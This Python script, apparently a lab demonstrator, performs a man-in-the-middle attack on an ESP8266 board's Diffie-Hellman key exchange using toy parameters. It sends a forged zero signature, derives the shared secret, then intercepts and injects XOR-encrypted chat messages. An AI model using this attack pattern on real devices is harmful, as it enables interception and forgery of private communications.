#
# mitm_unified_interactive.py
# This script attacks the ESP8266 and, if successful, allows the attacker
# to send messages to the victim from the terminal.
#

import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import parse_qs
import random
import requests

# --- CONFIGURATION ---
ATTACKER_IP = '10.250.36.102' 
PORT = 80
BOARD_A_IP = '10.250.36.101' # The victim
P = 23
G = 5

# --- Global variables & Threading ---
attacker_private_key = random.randint(2, P - 2)
attacker_public_key = 0
shared_secret_with_a = 0
# This event will signal the main thread when the attack is successful
handshake_successful = threading.Event()

def mod_exp(base, exp, mod):
    """Performs modular exponentiation."""
    result = 1
    base %= mod
    while exp > 0:
        if exp % 2 == 1: result = (result * base) % mod
        exp >>= 1
        base = (base * base) % mod
    return result

def encrypt_decrypt(input_str, key):
    """Performs XOR encryption/decryption."""
    output = ""
    for char in input_str:
        output += chr(ord(char) ^ (key % 256))
    return output

class MITMServer(BaseHTTPRequestHandler):
    """HTTP server that performs the MITM attack."""
    
    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length).decode('utf-8')
        params = parse_qs(post_data)

        # --- Intercept messages from Board A if attack was successful ---
        if self.path == '/receive_chat':
            if shared_secret_with_a != 0:
                encrypted_msg = params.get('msg', [''])[0]
                decrypted_msg = encrypt_decrypt(encrypted_msg, shared_secret_with_a)
                print(f"\n\n<-- INTERCEPTED MSG from Board A: '{decrypted_msg}'")
                print("Enter message to send > ", end="", flush=True) # Re-prompt user
                self.send_response(200)
            else:
                self.send_response(403) # Forbidden
            self.end_headers()
            return
            
        # --- Handle the initial "ready" signal from the victim ---
        if self.path == '/ready':
            print("\n[+] Received 'ready' signal from Board A. Launching MITM attack...")
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"Ready ACK")
            # Launch attack in a new thread to avoid blocking the server
            threading.Thread(target=launch_attack).start()
            return

        self.send_response(404).end_headers()

    def log_message(self, format, *args):
        return # Suppress logs for cleaner output

def launch_attack():
    """Performs the key exchange attack against Board A."""
    global shared_secret_with_a
    url = f"http://{BOARD_A_IP}/key_exchange"
    
    fake_signature = 0 
    payload = {
        'publicKey': attacker_public_key,
        'signature': fake_signature
    }
    
    print(f"[*] Sending DH public key {attacker_public_key} and FAKE signature {fake_signature} to Board A...")
    
    try:
        response = requests.post(url, data=payload, timeout=5)
        
        if response.status_code == 403: # ATTACK BLOCKED
            print("\n=======================================================")
            print("   ATTACK FAILED! ")
            print("=======================================================")
            
        elif response.status_code == 200: # ATTACK SUCCESSFUL
            print("\n=======================================================")
            print("   ATTACK SUCCESSFUL! ")
            
            response_data = parse_qs(response.text)
            board_a_public_key = int(response_data['publicKey'][0])
            print(f"  [*] Received Board A's public key: {board_a_public_key}")
            
            shared_secret_with_a = mod_exp(board_a_public_key, attacker_private_key, P)
            print(f"  🔑 Calculated shared secret with Board A: {shared_secret_with_a}")
            print("=======================================================")
            # Signal the main thread that it can now start the interactive chat
            handshake_successful.set()
        else:
            print(f"\n[!] UNEXPECTED RESPONSE! Board A responded with HTTP {response.status_code}.")
            
    except requests.exceptions.RequestException as e:
        print(f"\n[!] Error contacting Board A: {e}")

if __name__ == '__main__':
    attacker_public_key = mod_exp(G, attacker_private_key, P)
    print("--- ESP8266 MITM Attack Demonstrator (Interactive) ---")
    print(f"[*] Attacker's public key: {attacker_public_key}")
    
    # --- Start the server in a background thread ---
    server_address = (ATTACKER_IP, PORT)
    httpd = HTTPServer(server_address, MITMServer)
    server_thread = threading.Thread(target=httpd.serve_forever)
    server_thread.daemon = True # Allows main program to exit even if thread is running
    server_thread.start()
    
    print(f"[*] Attacker server running on http://{ATTACKER_IP}:{PORT}")
    print("[*] Waiting for Board A to send its 'ready' signal...")
    
    # --- Wait for a successful attack before enabling chat ---
    handshake_successful.wait() # This line will pause until the event is set
    
    print("\n---  Interactive Chat with Board A is ACTIVE ---")
    print("--- Type a message and press Enter to send ---")
    
    while True:
        try:
            message_to_send = input("Enter message to send > ")
            if message_to_send and shared_secret_with_a != 0:
                encrypted_message = encrypt_decrypt(message_to_send, shared_secret_with_a)
                
                url_send = f"http://{BOARD_A_IP}/receive_chat"
                payload_send = {'msg': encrypted_message}
                
                try:
                    requests.post(url_send, data=payload_send, timeout=5)
                    print(f"--> Sent encrypted message to Board A: '{encrypted_message}'")
                except requests.exceptions.RequestException as e:
                    print(f"[!] Error sending message to Board A: {e}")
        except KeyboardInterrupt:
            print("\n[*] Shutting down attacker script.")
            httpd.shutdown()
            break